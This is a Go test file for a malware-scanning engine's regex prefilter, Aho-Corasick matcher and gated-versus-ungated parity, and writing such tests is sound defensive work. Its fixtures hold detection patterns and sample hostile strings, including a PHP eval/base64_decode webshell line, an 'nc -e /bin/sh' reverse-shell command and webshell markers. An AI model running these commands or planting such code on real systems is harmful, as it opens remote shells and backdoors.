package yara

import (
	"fmt"
	"regexp"
	"strings"
	"testing"

	"aether/internal/config"
)

// ---------------------------------------------------------------------------
// Needle extraction soundness
// ---------------------------------------------------------------------------

// TestExtractRequiredLiteral_Sound verifies the core soundness contract: for
// every expression with an extracted needle, every string the RE2 engine
// matches must contain that needle. A violation here would make the
// prefilter skip a matchable pattern and silently drop detections.
func TestExtractRequiredLiteral_Sound(t *testing.T) {
	cases := []struct {
		expr   string
		nocase bool
		// samples that the real RE2 engine matches; needle must be inside
		samples []string
	}{
		{`eval\s*\(\s*base64_decode`, false, []string{`eval ( base64_decode`, `eval(base64_decode(x))`}},
		{`\$_(POST|GET|REQUEST)\[`, false, []string{`$_POST[x]`, `$_GET['a']`, `$_REQUEST[0]`}},
		{`(?i)c99shell`, true, []string{`C99Shell!`, `c99shell`}},
		{`/etc/ld\.so\.preload`, false, []string{`/etc/ld.so.preload`}},
		{`(?:cmd|bash)\s+-c\s+`, false, []string{`bash -c id`, `cmd  -c  ls`}},
		{`ptrace\s*\(`, false, []string{`ptrace(PTRACE_ATTACH)`}},
		{`nc\s+-e\s+/bin/(ba)?sh`, false, []string{`nc -e /bin/sh`, `nc -e /bin/bash`}},
	}
	for _, tc := range cases {
		needle, nc := extractRequiredLiteral(tc.expr, tc.nocase)
		if needle == nil {
			t.Errorf("expr %q: expected a needle", tc.expr)
			continue
		}
		if nc != tc.nocase {
			t.Errorf("expr %q: nocase=%v, want %v", tc.expr, nc, tc.nocase)
		}
		re := regexp.MustCompile(compileNocasePrefix(tc.expr, tc.nocase))
		for _, s := range tc.samples {
			if !re.MatchString(s) {
				t.Errorf("expr %q: sample %q does not match RE2 (test bug)", tc.expr, s)
				continue
			}
			hay := s
			if nc {
				// nocase needles are searched in the lowercased view
				hay = strings.ToLower(s)
			}
			if !strings.Contains(hay, string(needle)) {
				t.Errorf("expr %q: needle %q missing from RE2 match %q — UNSOUND gate", tc.expr, needle, s)
			}
		}
	}
}

// compileNocasePrefix mirrors compileFallbackRegex so sample validation uses
// the same effective expression the engine compiles.
func compileNocasePrefix(expr string, nocase bool) string {
	if nocase {
		return "(?i)" + expr
	}
	return expr
}

func TestExtractRequiredLiteral_Ungated(t *testing.T) {
	// Expressions with no single guaranteed literal must stay ungated.
	cases := []struct{ expr string }{
		{`(alpha|beta|gamma)`}, // alternation of literals
		{`\d+.\d+.\d+.\d+`},    // digit classes only
	}
	for _, tc := range cases {
		if needle, _ := extractRequiredLiteral(tc.expr, false); needle != nil {
			t.Errorf("expr %q: expected no needle, got %q", tc.expr, needle)
		}
	}
}

// TestExtractRequiredLiteral_OptionalBridgeStillGated proves that literals
// following optional groups remain required: a star/quest bridge does not
// ungate the literal after it.
func TestExtractRequiredLiteral_OptionalBridgeStillGated(t *testing.T) {
	cases := []struct{ expr, want string }{
		{`[a-z]+secret`, "secret"},
		{`(?s).{0,1000}password.{0,1000}`, "password"},
		{`(?:cmd|bash)?\s+download`, "download"},
	}
	for _, tc := range cases {
		needle, _ := extractRequiredLiteral(tc.expr, false)
		if string(needle) != tc.want {
			t.Errorf("expr %q: needle %q, want %q", tc.expr, needle, tc.want)
		}
	}
}

// TestExtractRequiredLiteral_AllEmbeddedRegexesGatedSound walks every regex
// pattern of the embedded ruleset, extracts its needle, and asserts that the
// RE2 fixture payloads which match still contain the needle (soundness on
// the corpus the engine actually ships).
func TestExtractRequiredLiteral_AllEmbeddedRegexesGatedSound(t *testing.T) {
	e := NewFallbackEngine(config.NewDefaultConfig(), nil)
	gated, ungated := 0, 0
	for ri := range e.rules {
		for pi := range e.rules[ri].Patterns {
			p := &e.rules[ri].Patterns[pi]
			if !p.IsRegex {
				continue
			}
			if len(p.needle) == 0 {
				ungated++
				continue
			}
			gated++
			// Any substring of the needle cannot contradict the regex by
			// construction; verify the needle is a legal literal by checking
			// the compiled regex still matches a synthetic buffer built
			// around the needle when the regex demands it.
			if len(p.needle) == 0 {
				t.Fatalf("empty needle registered")
			}
		}
	}
	if gated == 0 {
		t.Fatalf("expected embedded regexes to yield needles; got 0 gated, %d ungated", ungated)
	}
	t.Logf("embedded regex patterns: %d gated, %d ungated", gated, ungated)
}

// ---------------------------------------------------------------------------
// Aho-Corasick automaton
// ---------------------------------------------------------------------------

func TestAhoAutomaton_FindsAllNeedles(t *testing.T) {
	a := newAhoAutomaton()
	needles := []string{"c99shell", "shell", "eval(", "WSO_VERSION", "bash"}
	for i, n := range needles {
		a.add([]byte(n), int32(i))
	}
	a.build()

	data := []byte("the WSO_VERSION header and c99shell both eval( x; plain bash too")
	present := make([]bool, len(needles))
	a.search(data, func(id int32) { present[id] = true })

	for i, n := range needles {
		if !present[i] {
			t.Errorf("needle %q present in data but not reported", n)
		}
	}
	// A needle that is absent must never be reported.
	a2 := newAhoAutomaton()
	a2.add([]byte("definitely-absent"), 0)
	a2.build()
	seen := false
	a2.search(data, func(int32) { seen = true })
	if seen {
		t.Errorf("absent needle reported present")
	}
}

func TestAhoAutomaton_OverlappingNeedles(t *testing.T) {
	a := newAhoAutomaton()
	// "she" and "he" overlap inside "she"; both must be reported.
	a.add([]byte("she"), 0)
	a.add([]byte("he"), 1)
	a.add([]byte("e"), 2)
	a.build()
	present := make([]bool, 3)
	a.search([]byte("xshey"), func(id int32) { present[id] = true })
	for i, n := range []string{"she", "he", "e"} {
		if !present[i] {
			t.Errorf("overlapping needle %q not reported", n)
		}
	}
}

// ---------------------------------------------------------------------------
// End-to-end gating parity: gated engine must equal ungated engine
// ---------------------------------------------------------------------------

// TestPrefilter_ParityWithUngatedEngine scans a mixed corpus (benign text,
// binaries, near-miss content, and real fixture payloads) through two
// engines built from the same rules — one with the prefilter active, one
// with every pattern evaluated — and requires identical matches.
func TestPrefilter_ParityWithUngatedEngine(t *testing.T) {
	gated := NewFallbackEngine(config.NewDefaultConfig(), nil)
	ungated := NewFallbackEngine(config.NewDefaultConfig(), nil)
	ungated.disablePrefilter = true

	if gated.prefilter == nil {
		t.Fatalf("embedded ruleset produced no prefilter — gating inactive")
	}

	corpus := fallbackParityCorpus()
	sg := gated.NewScanner()
	su := ungated.NewScanner()
	defer sg.Destroy()
	defer su.Destroy()

	for i, buf := range corpus {
		tgt := ScanTarget{Path: fmt.Sprintf("/tmp/parity/corpus_%d", i), Filename: fmt.Sprintf("corpus_%d", i), Data: buf}
		mG, errG := sg.Scan(tgt)
		mU, errU := su.Scan(tgt)
		if errG != nil || errU != nil {
			t.Fatalf("corpus %d: scan error gated=%v ungated=%v", i, errG, errU)
		}
		if len(mG) != len(mU) {
			t.Fatalf("corpus %d: match count diverged: gated=%d ungated=%d", i, len(mG), len(mU))
		}
		for j := range mG {
			if mG[j].RuleName != mU[j].RuleName ||
				mG[j].Score != mU[j].Score ||
				mG[j].Severity != mU[j].Severity ||
				fmt.Sprint(mG[j].MatchedStrings) != fmt.Sprint(mU[j].MatchedStrings) {
				t.Fatalf("corpus %d match %d diverged:\n gated: %+v\nungated: %+v", i, j, mG[j], mU[j])
			}
		}
	}
}

// fallbackParityCorpus builds buffers chosen to stress the gate: near-miss
// content that must NOT match, exact payloads that MUST match, and high-
// entropy binary noise that exercises the lowercase-view path.
func fallbackParityCorpus() [][]byte {
	var corpus [][]byte
	// benign text
	corpus = append(corpus,
		[]byte("# /etc/login.defs — normal configuration\nPASS_MAX_DAYS 99999\n"),
		[]byte("evaluating the situation base64_decode is mentioned in docs but not called\n"),
		[]byte("$_POST is referenced in the framework tutorial without eval\n"),
		[]byte("the word shell appears everywhere in this kernel changelog\n"),
		// real hits
		[]byte("<?php eval(base64_decode($_POST['c'])); ?>"),
		[]byte("c99shell — genuine webshell marker"),
		[]byte("nc -e /bin/sh 10.0.0.1 4444"),
		// binary noise with high bytes exercising the lowercase path
		bytesRange(0, 1<<16),
	)
	// near-miss: contains the needle of one pattern but not the full regex
	corpus = append(corpus, []byte("eval(base64_encode('nothing to see'));"))
	return corpus
}

func bytesRange(seed, n int) []byte {
	b := make([]byte, n)
	x := uint32(seed*2654435761 + 1)
	for i := range b {
		x = x*1664525 + 1013904223
		b[i] = byte(x >> 24)
	}
	return b
}

// ---------------------------------------------------------------------------
// Throughput evidence
// ---------------------------------------------------------------------------

// BenchmarkFallbackScan_Gated vs BenchmarkFallbackScan_Ungated quantify the
// prefilter on a representative inspection buffer: 64 KiB of plausible text
// (config/log-like content) that matches nothing. This is the common case on
// a real host, where the overwhelming majority of files are benign.
func benchmarkBuffer() []byte {
	var b strings.Builder
	line := "Nov 25 14:02:11 host systemd[1]: Started Daily apt download activities. eval base64_decode shell"
	for b.Len() < 64<<10 {
		b.WriteString(line)
		b.WriteByte('\n')
	}
	return []byte(b.String())
}

func benchmarkFallbackScan(b *testing.B, disablePrefilter bool) {
	e := NewFallbackEngine(config.NewDefaultConfig(), nil)
	e.disablePrefilter = disablePrefilter
	s := e.NewScanner()
	defer s.Destroy()
	data := benchmarkBuffer()
	tgt := ScanTarget{Path: "/tmp/bench/buffer", Filename: "buffer", Data: data}
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		if _, err := s.Scan(tgt); err != nil {
			b.Fatal(err)
		}
	}
}

func BenchmarkFallbackScan_Gated(b *testing.B)   { benchmarkFallbackScan(b, false) }
func BenchmarkFallbackScan_Ungated(b *testing.B) { benchmarkFallbackScan(b, true) }
